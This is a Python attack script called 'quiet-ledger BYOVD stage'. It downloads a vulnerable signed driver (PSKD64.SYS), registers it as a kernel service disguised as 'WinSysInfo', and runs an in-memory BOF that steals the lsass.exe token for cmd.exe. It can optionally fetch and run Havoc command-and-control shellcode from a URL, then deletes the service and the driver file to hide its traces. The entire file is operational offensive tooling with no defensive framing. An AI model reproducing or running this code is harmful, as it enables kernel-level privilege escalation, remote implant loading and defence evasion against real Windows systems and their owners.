#!/usr/bin/env python3
r"""quiet-ledger BYOVD stage (PSKD64.SYS).

Runs inside the signed python.exe host. Fetches the signed vulnerable driver,
registers/starts it as a kernel service, then executes the PSKD64 backend BOF
(`z:copytokenA`) in memory via loader/bof_loader.py.

Usage:
    python byovd_agent.py <driver_url_or_path> [--bof loader/pskd.x64.o]
        [--service WinSysInfo] [--stage-path C:\ProgramData\WinSysInfo\driver\WinSysInfo.sys]
        [--target cmd.exe] [--source lsass.exe] [--sha256 HASH] [--no-cleanup]
"""

import argparse
import ctypes
import hashlib
import os
import shutil
import sys
import time
import urllib.request
from ctypes import wintypes

HERE = os.path.dirname(os.path.abspath(__file__))
LOADER_DIR = os.path.join(HERE, "..", "loader")
sys.path.insert(0, LOADER_DIR)

import bof_loader  # noqa: E402

DEFAULT_DRIVER_SHA256 = "3ff88de6146de4a92728240692a4dfc43af8816d34fce69a5fad7cf2b5eaa785"
OFFSET_PROFILES = {
    19045: (0x448, 0x4B8, 0x5A8),
}

SC_MANAGER_ALL_ACCESS = 0xF003F
SERVICE_ALL_ACCESS = 0xF01FF
SERVICE_KERNEL_DRIVER = 1
SERVICE_DEMAND_START = 3
SERVICE_ERROR_NORMAL = 1
SERVICE_CONTROL_STOP = 1
ERROR_SERVICE_EXISTS = 1073
MOVEFILE_DELAY_UNTIL_REBOOT = 0x4

advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
advapi32.OpenSCManagerW.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.DWORD]
advapi32.OpenSCManagerW.restype = wintypes.HANDLE
advapi32.CreateServiceW.argtypes = [
    wintypes.HANDLE,
    wintypes.LPCWSTR,
    wintypes.LPCWSTR,
    wintypes.DWORD,
    wintypes.DWORD,
    wintypes.DWORD,
    wintypes.DWORD,
    wintypes.LPCWSTR,
    wintypes.LPCWSTR,
    ctypes.c_void_p,
    wintypes.LPCWSTR,
    wintypes.LPCWSTR,
    wintypes.LPCWSTR,
]
advapi32.CreateServiceW.restype = wintypes.HANDLE
advapi32.OpenServiceW.argtypes = [wintypes.HANDLE, wintypes.LPCWSTR, wintypes.DWORD]
advapi32.OpenServiceW.restype = wintypes.HANDLE
advapi32.StartServiceW.argtypes = [wintypes.HANDLE, wintypes.DWORD, ctypes.c_void_p]
advapi32.StartServiceW.restype = wintypes.BOOL
advapi32.ControlService.argtypes = [wintypes.HANDLE, wintypes.DWORD, ctypes.c_void_p]
advapi32.ControlService.restype = wintypes.BOOL
advapi32.DeleteService.argtypes = [wintypes.HANDLE]
advapi32.DeleteService.restype = wintypes.BOOL
advapi32.CloseServiceHandle.argtypes = [wintypes.HANDLE]
advapi32.CloseServiceHandle.restype = wintypes.BOOL

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
kernel32.MoveFileExW.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.DWORD]
kernel32.MoveFileExW.restype = wintypes.BOOL


def sha256_file(path):
    digest = hashlib.sha256()
    with open(path, "rb") as handle:
        for chunk in iter(lambda: handle.read(65536), b""):
            digest.update(chunk)
    return digest.hexdigest().lower()


def fetch_driver(source, destination, expected_sha256):
    os.makedirs(os.path.dirname(destination), exist_ok=True)
    if os.path.isfile(source):
        shutil.copyfile(source, destination)
        print(f"[+] copied driver from local path: {source}")
    else:
        print(f"[*] fetching driver: {source}")
        request = urllib.request.Request(source, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(request, timeout=60) as response:
            with open(destination, "wb") as handle:
                shutil.copyfileobj(response, handle)
        print(f"[+] downloaded driver: {destination}")
    actual = sha256_file(destination)
    print(f"[*] driver sha256: {actual}")
    if expected_sha256 and actual != expected_sha256.lower():
        raise RuntimeError(f"driver hash mismatch: expected {expected_sha256}, got {actual}")


def create_and_start_service(service_name, driver_path):
    scm = advapi32.OpenSCManagerW(None, None, SC_MANAGER_ALL_ACCESS)
    if not scm:
        raise OSError(ctypes.get_last_error(), "OpenSCManagerW failed")
    try:
        svc = advapi32.OpenServiceW(scm, service_name, SERVICE_ALL_ACCESS)
        if not svc:
            svc = advapi32.CreateServiceW(
                scm,
                service_name,
                service_name,
                SERVICE_ALL_ACCESS,
                SERVICE_KERNEL_DRIVER,
                SERVICE_DEMAND_START,
                SERVICE_ERROR_NORMAL,
                driver_path,
                None,
                None,
                None,
                None,
                None,
            )
            if not svc:
                error = ctypes.get_last_error()
                if error != ERROR_SERVICE_EXISTS:
                    raise OSError(error, f"CreateServiceW({service_name}) failed")
                svc = advapi32.OpenServiceW(scm, service_name, SERVICE_ALL_ACCESS)
                if not svc:
                    raise OSError(ctypes.get_last_error(), f"OpenServiceW({service_name}) failed")
            else:
                print(f"[+] service created: {service_name}")
        else:
            print(f"[*] service exists: {service_name}")

        if not advapi32.StartServiceW(svc, 0, None):
            error = ctypes.get_last_error()
            if error != 1056:
                raise OSError(error, f"StartServiceW({service_name}) failed")
            print(f"[*] service already running: {service_name}")
        else:
            print(f"[+] service started: {service_name}")

        try:
            advapi32.CloseServiceHandle(svc)
        except Exception:
            pass
    finally:
        advapi32.CloseServiceHandle(scm)


def cleanup_service(service_name):
    scm = advapi32.OpenSCManagerW(None, None, SC_MANAGER_ALL_ACCESS)
    if not scm:
        return
    try:
        svc = advapi32.OpenServiceW(scm, service_name, SERVICE_ALL_ACCESS)
        if svc:
            status = (ctypes.c_byte * 64)()
            advapi32.ControlService(svc, SERVICE_CONTROL_STOP, status)
            if advapi32.DeleteService(svc):
                print(f"[+] service deleted: {service_name}")
            advapi32.CloseServiceHandle(svc)
    finally:
        advapi32.CloseServiceHandle(scm)


def parse_offsets(text):
    parts = [part.strip() for part in text.split(",")]
    if len(parts) != 3:
        raise ValueError("--offsets must be links,token,image (for example 0x448,0x4B8,0x5A8)")
    return tuple(int(part, 0) for part in parts)


def resolve_offsets(build, override):
    if override:
        offsets = parse_offsets(override)
        print(f"[*] using override offsets: links=0x{offsets[0]:X} token=0x{offsets[1]:X} image=0x{offsets[2]:X}")
        return offsets
    if build in OFFSET_PROFILES:
        offsets = OFFSET_PROFILES[build]
        print(f"[*] Windows build {build}: links=0x{offsets[0]:X} token=0x{offsets[1]:X} image=0x{offsets[2]:X}")
        return offsets
    raise RuntimeError(
        f"unsupported Windows build {build}; pass --offsets links,token,image for this build"
    )


def run_bof(bof_path, target, source, offsets):
    _base, _total, go_addr, _sections = bof_loader.load_bof(bof_path)
    packed = bof_loader.pack_args([
        "z:copytokenA",
        "z:" + target,
        "z:" + source,
        f"i:{offsets[0]}",
        f"i:{offsets[1]}",
        f"i:{offsets[2]}",
    ])
    args_buf = ctypes.create_string_buffer(packed, len(packed))
    out_buf = ctypes.create_string_buffer(16384)
    fn_type = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_int, ctypes.c_void_p, ctypes.c_int)
    fn = fn_type(go_addr)
    fn(ctypes.addressof(args_buf), len(packed), ctypes.addressof(out_buf), len(out_buf))
    text = out_buf.value.decode("ascii", "replace")
    sys.stdout.write(text)
    if text and not text.endswith("\n"):
        sys.stdout.write("\n")
    sys.stdout.flush()


def run_payload_bof(bof_path, url):
    if not os.path.isfile(bof_path):
        raise RuntimeError(f"Havoc loader BOF not found: {bof_path}")
    _base, _total, go_addr, _sections = bof_loader.load_bof(bof_path)
    packed = bof_loader.pack_args(["z:" + url])
    args_buf = ctypes.create_string_buffer(packed, len(packed))
    out_buf = ctypes.create_string_buffer(16384)
    fn_type = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_int, ctypes.c_void_p, ctypes.c_int)
    fn = fn_type(go_addr)
    fn(ctypes.addressof(args_buf), len(packed), ctypes.addressof(out_buf), len(out_buf))
    text = out_buf.value.decode("ascii", "replace")
    sys.stdout.write(text)
    if text and not text.endswith("\n"):
        sys.stdout.write("\n")
    sys.stdout.flush()


def main():
    parser = argparse.ArgumentParser(description="quiet-ledger BYOVD stage (PSKD64.SYS)")
    parser.add_argument("driver_source", help="HTTP(S) URL or local path to PSKD64.SYS")
    parser.add_argument("--bof", default=os.path.join(LOADER_DIR, "pskd.x64.o"))
    parser.add_argument("--service", default="WinSysInfo")
    parser.add_argument("--stage-path", default=r"C:\ProgramData\WinSysInfo\driver\WinSysInfo.sys")
    parser.add_argument("--target", default="cmd.exe")
    parser.add_argument("--source", default="lsass.exe")
    parser.add_argument("--sha256", default=DEFAULT_DRIVER_SHA256)
    parser.add_argument("--offsets", help="override offsets: links,token,image")
    parser.add_argument("--havoc-url", help="optional Havoc shellcode URL to load via loader/load_payload.x64.o after token swap")
    parser.add_argument("--havoc-bof", default=os.path.join(LOADER_DIR, "load_payload.x64.o"))
    parser.add_argument("--no-cleanup", action="store_true")
    args = parser.parse_args()

    if not os.path.isfile(args.bof):
        print(f"[-] BOF not found: {args.bof}")
        return 1

    try:
        build = sys.getwindowsversion().build
        offsets = resolve_offsets(build, args.offsets)
        fetch_driver(args.driver_source, args.stage_path, args.sha256)
        create_and_start_service(args.service, args.stage_path)
        run_bof(args.bof, args.target, args.source, offsets)
        if args.havoc_url:
            print(f"[*] loading Havoc shellcode via {args.havoc_bof}: {args.havoc_url}")
            run_payload_bof(args.havoc_bof, args.havoc_url)
    except Exception as error:
        print(f"[-] {type(error).__name__}: {error}", file=sys.stderr)
        return 1
    finally:
        if not args.no_cleanup:
            cleanup_service(args.service)
            if os.path.exists(args.stage_path):
                if kernel32.MoveFileExW(args.stage_path, None, MOVEFILE_DELAY_UNTIL_REBOOT):
                    print("[+] driver file scheduled for delete on reboot")
    if args.havoc_url:
        print("[*] holding signed host process for Havoc payload thread")
        try:
            while True:
                time.sleep(3600)
        except KeyboardInterrupt:
            pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
